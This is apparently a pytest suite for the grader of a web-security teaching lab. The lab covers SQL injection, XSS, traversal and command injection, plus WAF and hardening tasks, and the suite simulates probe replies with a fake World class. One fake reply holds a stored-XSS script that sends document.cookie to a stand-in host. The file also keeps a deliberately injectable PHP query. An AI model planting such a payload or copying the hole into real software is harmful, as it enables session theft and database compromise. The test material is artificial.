"""The web application security lab (lab/sre/_DRAFT_misc/web-attacks.py) without Docker.

The attacks (parts 1 to 4) are graded on the per-instance values of the forms; the WAF and the
hardening (parts 5 to 7, bonus) on what the hidden probe observes.  A small synthetic *World* answers
the grader's HTTP probes and shell commands for a given set of flags (which parts were solved), so the
tests can prove 0 on an untouched project, the maximum after `final`, and that each part alone gives
its points — before any live capture exists.  Parts 5 and 6 are cumulative (part 6 builds on part 5's
CRS), so `solve_part6` alone scores part 5 as well, exactly as the approved design states.

Once real evaluations are recorded in tests/mock_data/web_attacks/, TestReplay replays them.
"""
import datetime
import importlib.util
import json
import re
import sys
from pathlib import Path

import pytest

from SRE import params
from http_proxy import META_MARK

_REPO = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(_REPO / 'lib'))

import web_attacks as wa  # noqa: E402

_LAB_PATH = _REPO / 'lab' / 'sre' / '_DRAFT_misc' / 'web-attacks.py'
MOCK = _REPO / 'tests' / 'mock_data' / 'web_attacks'

POINTS = {'part1': 10, 'part2': 16, 'part3': 14, 'part4': 12, 'part5': 18, 'part6': 14, 'part7': 16,
          'bonus_fix': 6}
BONUS_PARTS = ('bonus_fix',)


@pytest.fixture(scope='module')
def lab():
    spec = importlib.util.spec_from_file_location('web_attacks_lab_under_test', _LAB_PATH)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


@pytest.fixture(scope='module')
def data(lab):
    d = lab.Data.generate()
    d.compute_post_generate()
    return d


def _running_name():
    return params.get_running_lab_name(lab_name=_LAB_PATH.name, instance_start_date=datetime.datetime(2000, 1, 1),
                                       username='check')


@pytest.fixture()
def ns(lab, data, tmp_pub_dir):
    return lab.NetScheme(data=data, running_lab_name=_running_name())


# ---------------------------------------------------------------------------
# helpers
# ---------------------------------------------------------------------------


def _state_ops(ns, name):
    ns._ops, ns._host_ops = {}, {}
    ns.reset_state_results()
    ns._pending = {}
    getattr(ns, name)()
    ops = {}
    for step in sorted(ns._ops):
        for machine, op_list in ns._ops[step].items():
            ops.setdefault((step, machine), []).extend(op_list)
    return ops


def _cmds(ops, machine=None):
    return [str(op) for (s, m), op_list in ops.items() for op in op_list
            if (machine is None or m == machine) and isinstance(op, str)]


def _files(ops, machine=None):
    return {op.filename: op.content.decode() for (s, m), op_list in ops.items() for op in op_list
            if (machine is None or m == machine) and hasattr(op, 'filename')}


def reply_out(code, headers=None, body=''):
    """A fake ``curl -D - -o - -w ...`` output that http_proxy.parse_reply decodes into an
    HttpReply with *code*, *headers* and *body*."""
    lines = [f"HTTP/1.1 {code} X"]
    for k, v in (headers or {}).items():
        lines.append(f"{k}: {v}")
    head = "\r\n".join(lines) + "\r\n\r\n"
    return head + body + f"\n{META_MARK}1.1 0.01\n===SRE_CODE {code}", 0


MODSEC_403 = "<html><body>ModSecurity Action</body></html>"


class World:
    """Answers the grader's probes for a given set of solved-part flags."""

    def __init__(self, data, *, stored_xss=False, waf=False, crs=False, exclusion=False,
                 hardened=False, throttle=False, fixed=False):
        self.d = data
        self.app_ip = str(data.ips.app.ip)
        self.waf_ip = str(data.ips.waf.ip)
        self.flags = dict(stored_xss=stored_xss, waf=waf, crs=crs, exclusion=exclusion,
                          hardened=hardened, throttle=throttle, fixed=fixed)

    def __call__(self, machine, command, step):
        f = self.flags
        a = self.d.app
        if 'seq 1 8' in command:                       # the login-rate-limit loop
            codes = ['401'] * 4 + ['429'] * 4 if f['throttle'] else ['401'] * 8
            return "\n".join(codes) + "\n", 0
        if command.lstrip().startswith('cat ') and 'security2.conf' in command:   # the WAF configuration
            if not f['waf']:
                return '', 0
            txt = "SecRuleEngine On\n"
            if f['crs']:
                txt += "IncludeOptional /usr/share/modsecurity-crs/*.load\n"
            return txt, 0
        # the HTTP probes
        on_waf = f"::{self.waf_ip}:" in command
        waf_blocks = f['waf'] and f['crs']
        if on_waf:
            if 'book.php' in command and 'UNION' in command:          # SQLi probe
                return reply_out(403, body=MODSEC_403) if waf_blocks else reply_out(200, body="book")
            if 'search.php' in command and 'script' in command:        # XSS probe
                return reply_out(403, body=MODSEC_403) if waf_blocks else reply_out(200, body="results")
            if 'search.php' in command:                                # the false-positive search
                blocked = waf_blocks and not f['exclusion']
                return reply_out(403, body=MODSEC_403) if blocked else reply_out(200, body="results")
            return reply_out(200, body="home")                         # benign (index.php)
        # on app
        if command.lstrip().startswith('cat ') and 'book.php' in command:            # bonus source check
            if f['fixed']:
                return ("<?php $st = db()->prepare('SELECT id, title, author, price FROM books "
                        "WHERE id = ?'); $st->execute([$id]);\n", 0)
            return ('<?php $sql = "SELECT id, title, author, price FROM books WHERE id = " . $id;\n', 0)
        if 'login.php' in command and '--data' in command:
            cookie = f"{wa.COOKIE}=deadbeef; path=/"
            if f['hardened']:
                cookie += "; HttpOnly; SameSite=Strict"
            return reply_out(200, headers={"Set-Cookie": cookie}, body="Signed in")
        if 'comments.php' in command:
            body = "<div class=\"review\"><b>store</b>: Great shop!</div>"
            if f['stored_xss']:
                body += ("<div class=\"review\"><b>analyst</b>: <script>new Image().src="
                         "'http://x:8000/x?c='+encodeURIComponent(document.cookie)</script></div>")
            return reply_out(200, body=body)
        if 'book.php' in command and 'UNION' in command:               # bonus injection on app
            body = "<p>No such book.</p>" if f['fixed'] else f"<h2>{a['api_key']}</h2>"
            return reply_out(200, body=body)
        if 'book.php' in command:                                      # book.php?id=1
            return reply_out(200, body=f"<h2>{self.d.books[0][1]}</h2>")
        if 'index.php' in command:                                     # app home (part 7 headers)
            headers = {"X-App-Version": a["version"]}
            if f['hardened']:
                headers.update({"Content-Security-Policy": "default-src 'self'", "X-Frame-Options": "DENY",
                                "X-Content-Type-Options": "nosniff", "Referrer-Policy": "no-referrer"})
            return reply_out(200, headers=headers, body="home")
        return reply_out(404, body="nope")


def _simulate(lab, data, world, answers=None):
    """Multi-pass grade() like run_tests(), feeding *world* for the outputs; *answers* names the
    solve state whose cheat answers fill the forms."""
    ns = lab.NetScheme(data=data, running_lab_name=_running_name())
    grade = lab.Grade(net_scheme=ns)
    grade._default_language = lab.default_language
    keys, step = None, 1
    while True:
        grade.reset_before_grade()
        grade.grade()
        current = {(m, s): set(cmds) for (m, s), cmds in grade.get_tests().items()}
        if keys is None:
            keys = current
            grade._answers = dict(grade.get_cheat_answers(answers) or {}) if answers else {}
        else:
            assert current == keys, "the registered tests changed between two passes"
        if step > grade.max_step:
            break
        for (m, s), cmds in grade.get_tests().items():
            if s == step:
                for key in list(cmds):
                    cmds[key] = world(m, key[0], s)
        step += 1
    return grade


def _grades(grade):
    return {str(e.title): (e.grade, e.max_grade) for e in grade.get_grade_list()}


def _totals(grade):
    els = grade.get_grade_list()
    return (sum(e.grade for e in els if not e.bonus), sum(e.grade for e in els if e.bonus))


def _part_scores(grade):
    """{part title: points scored in it}."""
    out = {}
    for e in grade.get_grade_list():
        out[str(e.grade_part)] = out.get(str(e.grade_part), 0) + e.grade
    return out


# ---------------------------------------------------------------------------
# data
# ---------------------------------------------------------------------------


class TestData:
    def test_round_trip(self, lab, data):
        again = lab.Data.from_json(data.to_json())
        assert again.app == data.app and again.backend == data.backend and again.answers == data.answers

    def test_app_and_backend_secrets_differ(self, data):
        for key in ('api_key', 'admin_secret', 'admin_token', 'traversal_flag', 'cmdi_token', 'db_pass'):
            assert data.app[key] != data.backend[key], key

    def test_answers_point_at_the_app_instance(self, data):
        a = data.app
        assert data.answers['api_key'] == a['api_key']
        assert data.answers['admin_secret'] == a['admin_secret']
        assert data.answers['columns'] == '4' and data.answers['secret_table'] == 'secrets'

    def test_victim_ip_is_the_victim(self, data):
        assert data.app['victim_ip'] == str(data.ips.victim.ip)
        assert data.backend['victim_ip'] == ''


# ---------------------------------------------------------------------------
# the files of initial
# ---------------------------------------------------------------------------


class TestInitial:
    def test_app_files(self, ns):
        ops = _state_ops(ns, 'initial')
        app = _files(ops, 'app')
        for name in ('index.php', 'book.php', 'search.php', 'comments.php', 'admin.php', 'login.php',
                     'view.php', 'tools.php', 'botlogin.php', 'config.php.bak', 'robots.txt'):
            assert f"{wa.DOCROOT}/{name}" in app, name
        assert wa.FLAG_FILE in app and wa.TOKEN_FILE in app
        # book.php is injectable at start (concatenation)
        assert "WHERE id = \" . $id" in app[f"{wa.DOCROOT}/book.php"]
        # the admin token and the API key are never in a web-root file (served or read by traversal):
        # they live only in /root/schema.sql (root 0600) and the database
        docroot_files = "".join(c for f, c in app.items() if f.startswith(wa.DOCROOT))
        assert ns.data.app['admin_token'] not in docroot_files
        assert ns.data.app['admin_secret'] not in docroot_files
        assert ns.data.app['api_key'] not in docroot_files
        # the leaked backup carries the shop password (recon) but not the vault password
        assert ns.data.app['db_pass'] in app[f"{wa.DOCROOT}/config.php.bak"]
        assert ns.data.app['vault_pass'] not in app[f"{wa.DOCROOT}/config.php.bak"]

    def test_waf_backend_and_skeleton(self, ns):
        ops = _state_ops(ns, 'initial')
        waf = _files(ops, 'waf')
        assert f"{wa.BACKEND_DOCROOT}/book.php" in waf
        assert "ProxyPass / http://127.0.0.1" in waf[wa.WAF_VHOST]
        assert "SecRuleEngine" not in waf[wa.WAF_VHOST]        # no WAF at start

    def test_victim_bot(self, ns):
        ops = _state_ops(ns, 'initial')
        assert wa.BOT_SCRIPT in _files(ops, 'victim')
        assert any('firefox-esr' in c for c in _cmds(ops, 'victim'))

    def test_hosts_on_every_machine(self, ns, lab):
        ops = _state_ops(ns, 'initial')
        for m in lab.MACHINES:
            assert _files(ops, m)['/etc/hosts'].count(lab.DOMAIN) == 1


# ---------------------------------------------------------------------------
# the states
# ---------------------------------------------------------------------------


SOLVE_MACHINES = {'solve_part1': set(), 'solve_part2': set(), 'solve_part3': {'app'}, 'solve_part4': set(),
                  'solve_part5': {'waf'}, 'solve_part6': {'waf'}, 'solve_part7': {'app'},
                  'solve_bonus_fix': {'app'}, 'final': {'app', 'waf'}}


class TestStates:
    @pytest.mark.parametrize('state', sorted(SOLVE_MACHINES))
    def test_machines(self, ns, state):
        assert {m for (_s, m) in _state_ops(ns, state)} == SOLVE_MACHINES[state]

    def test_part5_enables_security2_without_the_exclusion(self, ns):
        cmds = _cmds(_state_ops(ns, 'solve_part5'))
        files = _files(_state_ops(ns, 'solve_part5'))
        assert any('a2enmod security2' in c for c in cmds)
        assert not any('EXCLUSION' in f for f in files)

    def test_part6_adds_the_exclusion_and_keeps_the_crs(self, ns):
        files = _files(_state_ops(ns, 'solve_part6'))
        excl = [c for f, c in files.items() if 'EXCLUSION' in f]
        assert excl and 'SecRuleUpdateTargetById' in excl[0]

    def test_bonus_uses_a_prepared_statement(self, ns):
        book = _files(_state_ops(ns, 'solve_bonus_fix'))[f"{wa.DOCROOT}/book.php"]
        assert 'prepare(' in book and 'WHERE id = ?' in book


# ---------------------------------------------------------------------------
# the grade
# ---------------------------------------------------------------------------


class TestGrade:
    def test_parts_and_points(self, lab, data, tmp_pub_dir):
        grade = _simulate(lab, data, World(data), answers=None)
        parts = {}
        for e in grade.get_grade_list():
            parts.setdefault(str(e.grade_part), [0, set()])
            parts[str(e.grade_part)][0] += e.max_grade
            parts[str(e.grade_part)][1].add(bool(e.bonus))
        assert {p: v[0] for p, v in parts.items()} == POINTS
        assert all(v[1] == {p in BONUS_PARTS} for p, v in parts.items())
        assert _totals(grade) == (0, 0)

    def test_forms_have_their_final_cheat_answers(self, lab, data, tmp_pub_dir):
        grade = _simulate(lab, data, World(data), answers=None)
        final = grade.get_cheat_answers('final')
        forms = [q for q in grade.get_questions_ordered() if getattr(q, 'fields', None)]
        assert len(forms) == 5 and all(q.question_hash in final for q in forms)

    def test_every_question_has_a_fixed_unique_hash(self):
        text = _LAB_PATH.read_text()
        calls = re.findall(r'self\.question_(?:form|dummy|text)\(', text)
        hashes = re.findall(r'hash="([0-9a-f]{16})"', text)
        assert len(calls) == len(hashes) == len(set(hashes)) == 10


# ---------------------------------------------------------------------------
# independence: each part alone gives its points
# ---------------------------------------------------------------------------


# the flags each solve state turns on, and the parts it should make score
STATE_FLAGS = {
    'solve_part1': ({}, {'part1'}),
    'solve_part2': ({}, {'part2'}),
    'solve_part3': ({'stored_xss': True}, {'part3'}),
    'solve_part4': ({}, {'part4'}),
    'solve_part5': ({'waf': True, 'crs': True}, {'part5'}),
    'solve_part6': ({'waf': True, 'crs': True, 'exclusion': True}, {'part5', 'part6'}),
    'solve_part7': ({'hardened': True, 'throttle': True}, {'part7'}),
    'solve_bonus_fix': ({'fixed': True}, {'bonus_fix'}),
}


class TestIndependence:
    def test_untouched_is_zero(self, lab, data, tmp_pub_dir):
        grade = _simulate(lab, data, World(data), answers=None)
        assert _totals(grade) == (0, 0)

    @pytest.mark.parametrize('state', sorted(STATE_FLAGS))
    def test_each_part_alone(self, lab, data, state, tmp_pub_dir):
        flags, expected_parts = STATE_FLAGS[state]
        grade = _simulate(lab, data, World(data, **flags), answers=state)
        scored = {p for p, pts in _part_scores(grade).items() if pts > 0}
        assert scored == expected_parts, _part_scores(grade)
        total = sum(POINTS[p] for p in expected_parts)
        assert sum(x for x in _totals(grade)) == total

    def test_final_is_the_maximum(self, lab, data, tmp_pub_dir):
        flags = dict(stored_xss=True, waf=True, crs=True, exclusion=True, hardened=True, throttle=True, fixed=True)
        grade = _simulate(lab, data, World(data, **flags), answers='final')
        assert _part_scores(grade) == POINTS
        assert _totals(grade) == (100, 6)

    def test_final_without_the_forms_loses_only_the_form_answers(self, lab, data, tmp_pub_dir):
        flags = dict(stored_xss=True, waf=True, crs=True, exclusion=True, hardened=True, throttle=True, fixed=True)
        grade = _simulate(lab, data, World(data, **flags), answers=None)
        lost = {t for t, (g, m) in _grades(grade).items() if g != m}
        # the form elements (recon, sqli, the two xss form answers, traversal, cmdi, detection mode)
        assert lost == {'recon_version', 'recon_robots', 'recon_backup', 'recon_listing',
                        'sqli_columns', 'sqli_table', 'sqli_key', 'xss_admin_secret', 'xss_cookie_flag',
                        'xss_reflected', 'traversal_flag', 'cmdi_token', 'waf_detection_only'}

    def test_everything_but_the_exclusion(self, lab, data, tmp_pub_dir):
        """CRS on but no exclusion: the false positive stays blocked, part 6 is lost, the rest kept."""
        flags = dict(stored_xss=True, waf=True, crs=True, exclusion=False, hardened=True, throttle=True, fixed=True)
        grade = _simulate(lab, data, World(data, **flags), answers='final')
        scored = _part_scores(grade)
        assert scored['part6'] == 0 and scored['part5'] == 18
        assert _totals(grade) == (100 - 14, 6)


# ---------------------------------------------------------------------------
# the course holds no value of the instance
# ---------------------------------------------------------------------------


class TestCourse:
    def test_course_is_generic(self, lab, tmp_pub_dir):
        from SRE.common import TranslatedText
        from SRE.informations import resolve_informations

        def course_of(d):
            ns = lab.NetScheme(data=d, running_lab_name=_running_name())
            resolved, _ = resolve_informations(ns.informations)
            return resolved.resolve('en') if isinstance(resolved, TranslatedText) else str(resolved)

        d1, d2 = lab.Data.generate(), lab.Data.generate()
        assert d1.app['api_key'] != d2.app['api_key']       # the instances really differ
        assert course_of(d1) == course_of(d2)


# ---------------------------------------------------------------------------
# replay of real evaluations (once tests/mock_data/web_attacks/ exists)
# ---------------------------------------------------------------------------


def _have(kind):
    return (MOCK / f'{kind}.json').exists()


class TestReplay:
    @staticmethod
    def _replay(lab, kind):
        captured = json.loads((MOCK / f'{kind}.json').read_text())
        stored = json.loads(captured['data'])
        stored['__type__'] = f"{lab.Data.__module__}.{lab.Data.__qualname__}"
        data = lab.Data.from_json(json.dumps(stored))

        def output(machine, command, step):
            return tuple(captured['outputs'][f"{machine} {step}"][command])

        return data, output, captured

    @pytest.mark.skipif(not _have('untouched'), reason='no live capture yet')
    def test_untouched(self, lab, tmp_pub_dir):
        data, output, captured = self._replay(lab, 'untouched')
        grade = _simulate(lab, data, lambda m, c, s: output(m, c, s), answers=None)
        assert _totals(grade) == (0, 0) == tuple(captured['total'])

    @pytest.mark.skipif(not _have('final'), reason='no live capture yet')
    def test_final(self, lab, tmp_pub_dir):
        data, output, captured = self._replay(lab, 'final')
        grade = _simulate(lab, data, lambda m, c, s: output(m, c, s), answers='final')
        assert _totals(grade) == (100, 6) == tuple(captured['total'])
